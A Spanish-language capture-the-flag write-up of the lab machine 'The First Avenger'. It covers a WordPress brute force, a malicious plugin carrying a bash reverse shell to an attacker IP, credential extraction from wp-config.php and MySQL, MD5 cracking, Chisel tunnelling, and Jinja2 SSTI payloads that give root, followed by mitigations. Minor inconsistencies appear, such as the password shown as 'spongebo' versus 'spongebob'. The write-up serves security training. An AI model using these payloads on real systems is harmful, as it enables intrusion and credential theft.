## Información General

|Campo|Detalle|
|---|---|
|Plataforma|TheHackersLabs|
|Máquina|The First Avenger|
|Dificultad|Media|
|Sistema Operativo|Linux (Ubuntu)|
|IP Objetivo|192.168.241.197|
|Servicios Expuestos|SSH (22), HTTP (80)|
|Fecha|18 de octubre de 2026|

---

## Resumen del Ataque

La máquina **The First Avenger** es un reto multicapa que encadena explotación web, movimiento lateral y SSTI. El servidor HTTP contiene una instancia WordPress cuyo usuario administrativo (`admin`) tiene contraseña débil (`spongebob`). A través del panel administrativo se carga un plugin malicioso que proporciona acceso como `www-data`. Desde ese contexto, se extraen credenciales de MySQL del fichero `wp-config.php` que permiten acceder a una base de datos “oculta” (`top_secret`) con hashes de contraseñas de usuarios del sistema. El hash del usuario `steve` se crackea (→ `thecaptain`), permitiendo acceso SSH. Una vez dentro, se descubre un servicio interno en puerto 7092 (sin acceso directo desde el exterior). Mediante túnel Chisel se accede a ese servicio, que implementa un motor de plantillas vulnerable a **Server-Side Template Injection (SSTI)** ejecutando como `root`. La explotación de SSTI permite RCE directo como root.

---

## Técnicas Usadas

- Reconocimiento de puertos con Nmap (`-p-` y `-sC -sV`)
- Enumeración de directorios web con Gobuster
- Identificación de nombres virtuales vía código fuente HTML
- Enumeración de usuarios WordPress con WPScan
- Ataque de fuerza bruta contra credenciales WordPress
- Desarrollo y carga de plugins maliciosos en WordPress
- Generación de reverse shell via PHP
- Stabilización de shell interactiva
- Extracción de credenciales desde ficheros de configuración
- Enumeración de servicios locales (`ss -nltp`, `ss -tuln`)
- Acceso a MySQL y exfiltración de datos
- Cracking de hashes MD5 (CrackStation)
- Movimiento lateral SSH
- Tunneling de puertos con Chisel (reverse proxy)
- Identificación de Server-Side Template Injection (SSTI)
- Explotación de SSTI vía `cycler.__init__.__globals__` en motor de plantillas
- RCE a través de SSTI con acceso como root

---

## Desarrollo

1. Escaneo de puertos

```
sudo nmap -p- -sS --open --min-rate 5000 -vvv -n -Pn -oN port 192.168.241.197 
```   

![](images/IMG-20261018184916420.png)

2. Enumeración de versiones de servicio

```
nmap -p 22,80 -sC -sV -oN allport 192.168.241.197 
```

![](images/IMG-20261018184917003.png)

3. Acceso inicial al servidor web

```
http://192.168.241.197/
```

La página presenta un mensaje genérico sobre un grupo de ciberseguridad comunitario. Se procede con enumeración de directorios.

![](images/IMG-20261018184917202.png)

4. Enumeración de directorios

```
gobuster dir -u http://192.168.241.197 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,md,txt -t 125
```

![](images/IMG-20261018184917381.png)

Se descubre un directorio `wp1/` que sugiere una instancia WordPress.

5. Acceso a la instancia WordPress

```
http://192.168.241.197/wp1/
```

![](images/IMG-20261018184917583.png)

Dentro de la pagina observamos que puede existir un usuario admin.

![](images/IMG-20261018184917782.png)

Se observa una página WordPress estándar. El código fuente revela un nombre de dominio virtual:

```
<link rel='dns-prefetch' href='//thefirstavenger.thl' />
```

![](images/IMG-20261018184917981.png)

6. Configuración del nombre virtual

```
echo "192.168.241.197 thefirstavenger.thl" | sudo tee -a /etc/hosts
```

7. Enumeración de rutas WordPress

```
gobuster dir -u http://192.168.241.197/wp1/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,md,txt -t 125
```

![](images/IMG-20261018184918196.png)

Se identifica la estructura completa de WordPress incluyendo `wp-login.php`.

8. Acceso a login de WordPress

```
http://192.168.241.197/wp1/wp-login.php
```

![](images/IMG-20261018184918407.png)

9. Enumeración de usuarios con WPScan

```
wpscan --url http://thefirstavenger.thl/wp1/ --enumerate u 
```

Se enumera el usuario: **`admin`**

10. Fuerza bruta contra WordPress

```
wpscan --url http://thefirstavenger.thl/wp1/ -U admin -P /usr/share/wordlists/rockyou.txt
```

Username: **`admin`**, Password: **`spongebo`**

![](images/IMG-20261018184918607.png)

Ahora subiremos un plugin malicioso. Para esto vamos a la pestaña de `Plugins`, clickeamos en `Añadir nuevo plugin` y luego en `Subir Plugin`:

![](images/IMG-20261018184918806.png)

11. Desarrollo de plugin malicioso

Se crea un fichero `shell.php` con código que establece una reverse shell:

```
shell.php
```

```
<?php
/*
Plugin Name: ElPlugin
Description: Lo que te de la gana
Version: 4.0
Author: Tu pero yo en esta clase
*/

exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.241.130/1234 0>&1'");
?>
```

Se comprime para cumplir con el formato esperado por WordPress:

```
zip plugin.zip shell.php 
```

```
nc -lvnp 1234
```

12. Carga e instalación del plugin

Se accede al panel administrativo con las credenciales obtenidas. En la sección **Plugins → Añadir nuevo → Subir Plugin**, se carga `plugin.zip`.

![](images/IMG-20261018184918968.png)

damos a Instalar ahora

![](images/IMG-20261018184919153.png)

13. Activación del plugin y captura de reverse shell

Tras activar el plugin en WordPress:

![](images/IMG-20261018184919374.png)

Se obtiene acceso como `www-data`.

14. Stabilización de shell interactiva

```
script /dev/null -c bash
ctrl+Z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 33 columns 144
```

15. Enumeración del directorio WordPress

```
www-data@TheHackersLabs-Thefirstavenger:/var/www/html/wp1/wp-admin$ cd ..
www-data@TheHackersLabs-Thefirstavenger:/var/www/html/wp1$ ls
```

![](images/IMG-20261018184919558.png)

16. Extracción de credenciales de wp-config.php

```
www-data@TheHackersLabs-Thefirstavenger:/var/www/html/wp1$ cat wp-config.php
```

![](images/IMG-20261018184919732.png)

Se obtienen las credenciales: `wordpress:9pXYwXSnap4pqpg~7TcM9bPVXY&~RM9i3nnex%r`

17. Reconocimiento de servicios locales

```
www-data@TheHackersLabs-Thefirstavenger:/var/www/html/wp1$ ss -nltp
```

![](images/IMG-20261018184919928.png)

Se identifica un servicio en puerto **7092** escuchando solo localmente.

18. Acceso a MySQL

```
ww-data@TheHackersLabs-Thefirstavenger:/var/www/html/wp1$ mysql -u wordpress -p'9pXYwXSnap`4pqpg~7TcM9bPVXY&~RM9i3nnex%r' -h localhost wordpress
```

```
mysql> show databases;
```

![](images/IMG-20261018184920184.png)

Se descubre una base de datos sospechosa: **`top_secret`**

19. Enumeración de tablas en top_secret

```
mysql> use top_secret;
```

```
mysql> show tables;
```

![](images/IMG-20261018184920413.png)

20. Extracción de credenciales de usuarios del sistema

```
mysql> select * from avengers;
```

![](images/IMG-20261018184920625.png)

Se obtienen hashes MD5 de usuarios del sistema. Se identifica que solo dos usuarios tienen shell bash:

```
www-data@TheHackersLabs-Thefirstavenger:/var/www/html/wp1$ grep bash /etc/passwd
```

![](images/IMG-20261018184920829.png)

Utilizando CrackStation ([https://crackstation.net/](https://crackstation.net/)):

![](images/IMG-20261018184921059.png)

Se obtiene la contraseña del usuario `steve`: **`thecaptain`**

22. Movimiento lateral: SSH como steve

```
ssh steve@192.168.241.197
```

```
steve@TheHackersLabs-Thefirstavenger:~$ cat user.txt 
```

![](images/IMG-20261018184921282.png)

23. Reconocimiento de servicios locales desde steve

```
steve@TheHackersLabs-Thefirstavenger:~$ ss -tuln  
```

![](images/IMG-20261018184921509.png)

Se confirma el servicio en puerto 7092 local.

24. Preparación de túnel con Chisel

En la máquina atacante se descarga Chisel:

```
wget https://github.com/jpillora/chisel/releases/download/v1.13.0/chisel_1.13.0_linux_amd64.gz 

gunzip chisel_1.13.0_linux_amd64.gz 
chmod +x chisel_1.13.0_linux_amd64
```

Se sirve el binario:

```
python3 -m http.server 80
```

En la máquina víctima se descarga y configura:

```
steve@TheHackersLabs-Thefirstavenger:/tmp$ wget http://192.168.241.130/chisel_1.13.0_linux_amd64
```

```
steve@TheHackersLabs-Thefirstavenger:/tmp$ chmod +x chisel_1.13.0_linux_amd64
```

25. Establecimiento del túnel Chisel

En la máquina víctima se inicia el servidor Chisel:

```
steve@TheHackersLabs-Thefirstavenger:/tmp$ ./chisel_1.13.0_linux_amd64 server -p 9090
```

En la máquina atacante se conecta como cliente:

```
./chisel_1.13.0_linux_amd64 client 192.168.241.197:9090 127.0.0.1:7092
```

Ahora el puerto 7092 es accesible en `http://127.0.0.1:7092/` desde la máquina atacante.

26. Acceso al servicio interno (puerto 7092)

```
http://127.0.0.1:7092/
```

![](images/IMG-20261018184921731.png)

Se presenta una interfaz con funcionalidad de ejecución de comandos (aparentemente un “ping”).

27. Prueba de Server-Side Template Injection (SSTI)

Se introduce un payload matemático simple:

```
{{7*7}}
```

![](images/IMG-20261018184921933.png)a respuesta confirma que las expresiones entre `{{ }}` se evalúan en el servidor, indicando un motor de plantillas vulnerable a SSTI.

28. Identificación de contexto y acceso a RCE

Se intenta acceder a funciones del sistema operativo a través del contexto global del intérprete de Python:

```
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

![](images/IMG-20261018184922162.png)

El servicio se ejecuta como **root**, permitiendo RCE con máximos privilegios.

29. Explotación de SSTI para reverse shell

Se genera una reverse shell a través del payload SSTI:

```
{{ cycler.__init__.__globals__.os.popen('bash -c \"bash -i >& /dev/tcp/192.168.241.130/1234 0>&1\"').read() }}
```

![](images/IMG-20261018184922381.png)

En la máquina atacante se establece un listener:

```
nc -lvnp 1234
```

Tras enviar el payload:

![](images/IMG-20261018184922585.png)

Se obtiene acceso como **root**.

30. Captura de la flag final

```
root@TheHackersLabs-Thefirstavenger:/# cd /root
cat root.txt
```

![](images/IMG-20261018184922792.png)

---
## Lecciones Aprendidas

- **WordPress es un vector de ataque crítico**: credenciales débiles (`admin:spongebob`), combinadas con acceso a carga de plugins, proporcionan RCE directo. Las instancias WordPress requieren hardening serio: cambiar usuarios por defecto, políticas de contraseñas robustas, restricciones en carga de plugins.
- **Ficheros de configuración exponen credenciales**: `wp-config.php`, aunque esté en el servidor, es accesible si se compromete el usuario de la aplicación (`www-data`). Las credenciales allí presentes deben rotar frecuentemente y limitarse en privilegios.
- **Bases de datos “ocultas” no son seguridad**: una tabla con hashes de contraseñas de usuarios del sistema en una base de datos de aplicación es una decisión crítica de diseño que habilita movimiento lateral completo. Las credenciales de usuarios del sistema nunca deben almacenarse en el mismo servidor de bases de datos de la aplicación.
- **Servicios internales (puerto local) requieren protección en profundidad**: aunque un servicio escuche solo en `127.0.0.1`, debe estar protegido contra ejecución de código si es comprometido por otro proceso en el mismo servidor. SSTI en un motor de plantillas es un vector amplamente conocido.
- **Server-Side Template Injection es RCE directo**: permite acceso a espacios de nombres globales en Python (`cycler.__init__.__globals__.os`), convirtiendo la evaluación de templates en ejecución arbitraria de código. Nunca renderizar entrada del usuario en templates sin sanitización.
- **Túneles de puerto permiten acceso a servicios internos**: herramientas como Chisel permiten exponer servicios locales de máquinas comprometidas, expandiendo la superficie de ataque lateral.
- **Hashes MD5 son triviales de crackear**: crackstation.net y herramientas offline rompen la mayoría de hashes MD5 comunes en segundos. Las contraseñas de usuarios del sistema nunca deben hasharse con MD5.
- **La cadena de compromiso requiere múltiples pasos**: entrada web → RCE como www-data → extracción de credenciales → movimiento lateral SSH → exposición de servicio interno → SSTI → RCE como root. Cada paso introduce nuevos vectores.

---

## Medidas de Mitigación

- **Hardening de WordPress**: cambiar usuario administrativo de `admin`, aplicar políticas de contraseñas complejas, restringir o deshabilitar carga de plugins, usar WAF, auditar plugins regulares, aplicar parches.
- **Segregación de credenciales**: no almacenar contraseñas de usuarios del sistema en bases de datos de aplicación. Si es necesario, usar salted bcrypt/Argon2, nunca MD5 o SHA1.
- **Rotación de credenciales**: credenciales de base de datos (`wp-config.php`, ficheros de config) deben rotar frecuentemente y limitarse en privilegios (usuario de DB solo puede acceder a su propia base de datos).
- **Control de acceso en bases de datos**: usuarios MySQL deben limitarse a base de datos específica; nunca permitir acceso a múltiples bases de datos como `wordpress` a un usuario de aplicación.
- **Sanitización y validación en templates**: nunca renderizar entrada de usuario en motor de plantillas (Jinja2, etc.) sin usar filtros/encoding seguros. Usar autoescape y validación estricta.
- **Contención de servicios internos**: servicios locales deben protegerse con controles adicionales (firewall interno, namespace isolation, SELinux/AppArmor), asumiendo que procesos en el mismo host pueden estar comprometidos.
- **Auditoría de procesos con privilegios**: identificar qué servicios corren como root; muchos pueden ejecutarse como usuarios no-privilegiados con capacidades restringidas (capabilities de Linux).
- **Monitoreo de movimiento lateral**: detectar acceso SSH dentro de la red, enumeración de servicios internos, y establecimiento de túneles requiere logging centralizado y alertas (SIEM).
- **Eliminación de usuarios predefinidos**: cambiar todas las credenciales de ejemplo y desarrollo antes de desplegar en producción.
